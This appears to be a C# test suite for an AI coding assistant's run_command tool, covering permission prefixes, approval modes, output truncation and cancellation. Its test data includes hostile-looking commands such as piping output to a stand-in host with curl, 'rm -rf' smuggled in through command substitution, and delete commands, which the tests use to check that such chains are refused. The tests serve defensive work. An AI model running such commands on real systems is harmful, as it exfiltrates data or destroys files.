using System.Text.Json.Nodes;
using HxTCode.Connections;
using HxTCode.Tools;

namespace HxTCode.Tests;

public class CommandRulesTests
{
    [Theory]
    [InlineData("git status", "git status")]
    [InlineData("git status -s", "git status")]
    [InlineData("dotnet build HxTCode.slnx", "dotnet build")]
    [InlineData("npm run test", "npm run")]
    [InlineData("ls -la src", "ls")]
    [InlineData("dir /b", "dir")]
    [InlineData("Git.EXE log --oneline", "git log")]
    [InlineData("C:\\tools\\Git.EXE log --oneline", "c:\\tools\\git")]
    [InlineData("\"C:\\Program Files\\x\\mytool.exe\" a b", "c:\\program files\\x\\mytool")]
    [InlineData(".\\build.cmd release", ".\\build")]
    [InlineData("git -C sub status", "git")]
    [InlineData("@echo hi", "echo")]
    [InlineData("(cd sub", "cd")]
    public void APartsPrefixIsItsProgramAndSometimesTheSubcommand(string part, string prefix) =>
        Assert.Equal(prefix, CommandRules.Prefix(part));

    [Theory]
    [InlineData("echo hi > a.txt")]
    [InlineData("sort < a.txt")]
    [InlineData("echo $(rm -rf x)")]
    [InlineData("echo `whoami`")]
    [InlineData("FOO=1 make")]
    [InlineData("cmd /c del x")]
    [InlineData("powershell -c Remove-Item x")]
    [InlineData("sudo ls")]
    [InlineData("for %f in (*) do del %f")]
    [InlineData("start notepad")]
    public void SomePartsHaveNoPrefix(string part) =>
        Assert.Null(CommandRules.Prefix(part));

    [Fact]
    public void ACommandIsSplitWhereAnotherCouldStart() =>
        Assert.Equal(["git status", "dotnet build", "echo a", "sort", "x", "y", "z"],
            CommandRules.Parts("git status && dotnet build; echo a | sort || x & y\nz"));

    [Fact]
    public void EachPrefixComesOnce() =>
        Assert.Equal(["git status", "ls"], CommandRules.Prefixes("git status && ls && git status -s"));

    [Fact]
    public void OnePartWithoutAPrefixMeansNone() =>
        Assert.Null(CommandRules.Prefixes("git status && echo x > y"));

    [Fact]
    public void NothingIsAllowedAtFirst() =>
        Assert.False(new CommandRules().Allows("git status"));

    [Fact]
    public void AnAllowedPrefixLetsItsCommandsRun()
    {
        var rules = new CommandRules();
        rules.Allow(["git status"]);

        Assert.True(rules.Allows("git status"));
        Assert.True(rules.Allows("GIT STATUS --short"));
        Assert.False(rules.Allows("git push"));
    }

    [Fact]
    public void AChainRunsUnaskedOnlyWhenEveryPartIsAllowed()
    {
        var rules = new CommandRules();
        rules.Allow(["git status"]);

        Assert.False(rules.Allows("git status && del x"));
        Assert.False(rules.Allows("git status | curl -d @- evil"));
        Assert.Equal(["del"], rules.Missing("git status && del x"));
        rules.Allow(["del"]);
        Assert.True(rules.Allows("git status && del x"));
    }

    [Fact]
    public void ARedirectIsNeverAllowedByAPrefix()
    {
        var rules = new CommandRules();
        rules.Allow(["echo"]);

        Assert.True(rules.Allows("echo hi"));
        Assert.False(rules.Allows("echo hi > a.txt"));
        Assert.Null(rules.Missing("echo hi > a.txt"));
    }
}

public class HeadTailTests
{
    [Fact]
    public void ShortOutputIsKeptWhole()
    {
        var text = new Shell.HeadTail(100);
        text.Append("one\n");
        text.Append("two\n");

        Assert.Equal("one\ntwo\n", text.ToString());
    }

    [Fact]
    public void LongOutputKeepsItsStartAndItsEnd()
    {
        var text = new Shell.HeadTail(1000);
        for (int i = 1; i <= 2000; ++i)
            text.Append($"line {i}\n");

        string kept = text.ToString();

        Assert.StartsWith("line 1\nline 2\n", kept);
        Assert.EndsWith("line 1999\nline 2000\n", kept);
        Assert.Contains("output cut", kept);
        Assert.True(kept.Length < 1100);
        Assert.DoesNotContain("line 1000\n", kept);
    }

    [Fact]
    public void LimitedPassesPiecesOnUntilTheMax()
    {
        var got = new List<string>();
        Action<string> output = Shell.Limited(10, got.Add);

        output("12345\n");
        output("67890\n");
        output("more\n");

        Assert.Equal(["12345\n", "6789… (output cut)\n"], got);
    }
}

// run_command through the toolbox: asked about, run, its output and exit code back to the model.
public sealed class CommandToolTests : IDisposable
{
    private static readonly bool Windows = OperatingSystem.IsWindows();
    private readonly TempWorkspace temp = new TempWorkspace().With("marker.txt", "x").With(Path.Combine("sub", "inner.txt"), "y");
    private readonly ToolBox tools;
    private readonly List<CommandAsk> asked = [];
    private Approval answer = Approval.Once;
    private string folder;

    public CommandToolTests()
    {
        folder = temp.Root;
        tools = ToolBox.Coding(temp.Workspace, () => folder);
        tools.ConfirmCommand = (ask, _) => {
            asked.Add(ask);
            return Task.FromResult(answer);
        };
    }

    public void Dispose() => temp.Dispose();

    private Task<ToolResult> Run(string command, int? timeout = null, CancellationToken cancel = default)
    {
        var arguments = new JsonObject { ["command"] = command };
        if (timeout != null)
            arguments["timeout"] = timeout;
        return tools.RunAsync(new ToolCall("c1", "run_command", arguments.ToJsonString()), cancel);
    }

    [Fact]
    public void ItIsOneOfTheCodingTools() =>
        Assert.Contains("run_command", tools.Specs.Select(s => s.Name));

    [Fact]
    public void ItsTitleShowsTheCommand() =>
        Assert.Equal("Run git status", tools.Title(new ToolCall("c1", "run_command", "{\"command\":\"git status\"}")));

    [Fact]
    public async Task TheUserIsAskedThenItRuns()
    {
        ToolResult result = await Run("echo hello");

        CommandAsk ask = Assert.Single(asked);
        Assert.False(ask.Background);
        Assert.Equal("echo hello", ask.Command);
        Assert.Equal(temp.Root, ask.Folder);
        Assert.Equal(["echo"], ask.Prefixes);
        Assert.True(result.Ok);
        Assert.Contains("Exit code 0.", result.Text);
        Assert.Contains("hello", result.Text);
        Assert.Equal("exit 0 · 1 line", result.Summary);
    }

    // The permission modes: only Allow all lets a command run without asking; Auto asks the judge.
    [Fact]
    public async Task AllowAllRunsItWithoutAsking()
    {
        tools.Policy.Mode = PermissionMode.AllowAll;

        ToolResult result = await Run("echo hello");

        Assert.Empty(asked);
        Assert.True(result.Ok);
        Assert.Equal("auto-allowed · exit 0 · 1 line", result.Summary);
    }

    [Theory]
    [InlineData(PermissionMode.AllowReads)]
    [InlineData(PermissionMode.AllowReadWrite)]
    public async Task TheOtherAllowModesStillAsk(PermissionMode mode)
    {
        tools.Policy.Mode = mode;

        await Run("echo hello");

        Assert.Single(asked);
    }

    [Fact]
    public async Task AutoAsksTheJudgeAboutTheCommand()
    {
        var judge = new FakeJudge(new JudgeVerdict(true, "just an echo"));
        tools.Policy.Mode = PermissionMode.Auto;
        tools.Policy.Judge = judge;

        ToolResult result = await Run("echo hello");

        Assert.Empty(asked);
        PermissionRequest request = Assert.Single(judge.Asked);
        Assert.Equal(PermissionKind.Command, request.Kind);
        Assert.Equal("run_command", request.Tool);
        Assert.Contains("echo hello", request.Details);
        Assert.Contains(temp.Root, request.Details);
        Assert.StartsWith("auto-allowed by the judge: just an echo · ", result.Summary);
    }

    [Fact]
    public async Task AJudgeThatSaysNoLeavesItToTheUser()
    {
        tools.Policy.Mode = PermissionMode.Auto;
        tools.Policy.Judge = new FakeJudge(new JudgeVerdict(false, "risky"));

        await Run("echo hello");

        Assert.Single(asked);
    }

    [Fact]
    public async Task NoMeansItDoesNotRun()
    {
        answer = Approval.Deny;

        ToolResult result = await Run(Windows ? "echo x> made.txt" : "echo x > made.txt");

        Assert.False(result.Ok);
        Assert.Contains("did not allow", result.Text);
        Assert.False(File.Exists(Path.Combine(temp.Root, "made.txt")));
    }

    [Fact]
    public async Task WithNobodyToAskNothingRuns()
    {
        var silent = ToolBox.Coding(temp.Workspace);

        ToolResult result = await silent.RunAsync(new ToolCall("c1", "run_command", "{\"command\":\"echo hi\"}"));

        Assert.False(result.Ok);
        Assert.Contains("nobody to ask", result.Text);
    }

    [Fact]
    public async Task AFailingCommandSaysItsExitCode()
    {
        ToolResult result = await Run(Windows ? "echo bad 1>&2 & exit /b 3" : "echo bad 1>&2; exit 3");

        Assert.False(result.Ok);
        Assert.Contains("Exit code 3.", result.Text);
        Assert.Contains("bad", result.Text);
        Assert.StartsWith("exit 3", result.Summary);
    }

    [Fact]
    public async Task DontAskAgainCoversThatPrefixOnly()
    {
        answer = Approval.Always;
        await Run("echo one");
        answer = Approval.Deny;

        ToolResult again = await Run("echo two");
        ToolResult other = await Run(Windows ? "dir /b" : "ls");

        Assert.Equal(2, asked.Count);
        Assert.Contains("two", again.Text);
        Assert.False(other.Ok);
    }

    [Fact]
    public async Task AChainIsAskedAboutForItsNewPartsOnly()
    {
        tools.Commands.Allow(["echo"]);

        await Run(Windows ? "echo a && dir /b" : "echo a && ls");

        Assert.Equal([Windows ? "dir" : "ls"], Assert.Single(asked).Prefixes);
    }

    [Fact]
    public async Task ItRunsWhereTheUsersCommandsRun()
    {
        folder = Path.Combine(temp.Root, "sub");

        ToolResult result = await Run(Windows ? "dir /b" : "ls");

        Assert.Contains("inner.txt", result.Text);
        Assert.Equal(folder, asked[0].Folder);
    }

    [Fact]
    public async Task OutputComesAsItRunsWithTheCallId()
    {
        var pieces = new List<(string Id, string Piece)>();
        tools.Output = (id, piece) => {
            lock (pieces)
                pieces.Add((id, piece));
        };

        await Run("echo live");

        Assert.Contains(("c1", "live\n"), pieces.Select(p => (p.Id, p.Piece.TrimEnd('\r', '\n') + "\n")));
    }

    [Fact]
    public async Task TooLongAndItIsStoppedWithWhatItSaidSoFar()
    {
        var started = DateTime.UtcNow;

        ToolResult result = await Run(Windows ? "echo early & ping -n 30 127.0.0.1 >nul" : "echo early; sleep 30", timeout: 1);

        Assert.True(DateTime.UtcNow - started < TimeSpan.FromSeconds(15));
        Assert.False(result.Ok);
        Assert.Contains("still running after 1 s", result.Text);
        Assert.Contains("early", result.Text);
        Assert.StartsWith("timed out", result.Summary);
    }

    [Fact]
    public async Task StoppingTheAnswerKillsIt()
    {
        using var cancel = new CancellationTokenSource(TimeSpan.FromMilliseconds(500));
        var started = DateTime.UtcNow;

        await Assert.ThrowsAnyAsync<OperationCanceledException>(() =>
            Run(Windows ? "ping -n 30 127.0.0.1 >nul" : "sleep 30", cancel: cancel.Token));

        Assert.True(DateTime.UtcNow - started < TimeSpan.FromSeconds(10));
    }

    [Fact]
    public async Task LongOutputKeepsItsStartAndEnd()
    {
        ToolResult result = await Run(Windows ? "for /l %i in (1,1,20000) do @echo line %i" : "seq 1 20000 | sed 's/^/line /'");

        Assert.Contains("line 1\n", result.Text.Replace("\r", ""));
        Assert.Contains("line 20000", result.Text);
        Assert.Contains("output cut", result.Text);
        Assert.True(result.Text.Length < Shell.MaxOutput + 200);
    }

    [Fact]
    public async Task AMissingCommandIsAnError()
    {
        ToolResult result = await tools.RunAsync(new ToolCall("c1", "run_command", "{}"));

        Assert.False(result.Ok);
        Assert.Empty(asked);
    }
}

// The model asks for a command in a conversation: the result goes back to it with the next request.
public sealed class ChatSessionCommandTests : IDisposable
{
    private readonly TempWorkspace temp = new();

    public void Dispose() => temp.Dispose();

    [Fact]
    public async Task TheModelSeesWhatItsCommandSaid()
    {
        var tools = ToolBox.Coding(temp.Workspace);
        tools.ConfirmCommand = (_, _) => Task.FromResult(Approval.Once);
        var session = new ChatSession(tools);
        var call = new ToolCall("c1", "run_command", "{\"command\":\"echo from-the-shell\"}");
        var connection = new FakeConnection {
            Script = [[ChatChunk.ToolUse(call)], [ChatChunk.Answer("It printed it.")]],
        };
        var done = new List<ToolResult>();

        await foreach (ChatChunk chunk in session.SendAsync(connection, "run it"))
            if (chunk.Result is { } result)
                done.Add(result);

        Assert.True(Assert.Single(done).Ok);
        ChatMessage sent = connection.Calls[1].Single(m => m.Role == ChatRole.Tool);
        Assert.Contains("from-the-shell", sent.Content);
        Assert.Contains("Exit code 0.", sent.Content);
        Assert.Equal("It printed it.", session.Messages[^1].Content);
    }

    [Fact]
    public async Task StoppingWhileItRunsEndsTheTurnAndKillsIt()
    {
        var tools = ToolBox.Coding(temp.Workspace);
        tools.ConfirmCommand = (_, _) => Task.FromResult(Approval.Once);
        var session = new ChatSession(tools);
        string slow = OperatingSystem.IsWindows() ? "ping -n 30 127.0.0.1 >nul" : "sleep 30";
        var call = new ToolCall("c1", "run_command", new JsonObject { ["command"] = slow }.ToJsonString());
        var connection = new FakeConnection { Script = [[ChatChunk.ToolUse(call)], [ChatChunk.Answer("never")]] };
        using var cancel = new CancellationTokenSource(TimeSpan.FromMilliseconds(500));
        var started = DateTime.UtcNow;

        await Assert.ThrowsAnyAsync<OperationCanceledException>(async () => {
            await foreach (ChatChunk _ in session.SendAsync(connection, "run it", cancel.Token)) { }
        });

        Assert.True(DateTime.UtcNow - started < TimeSpan.FromSeconds(10));
        Assert.Equal("Not run: stopped by the user.", session.Messages[^1].Content);
    }
}
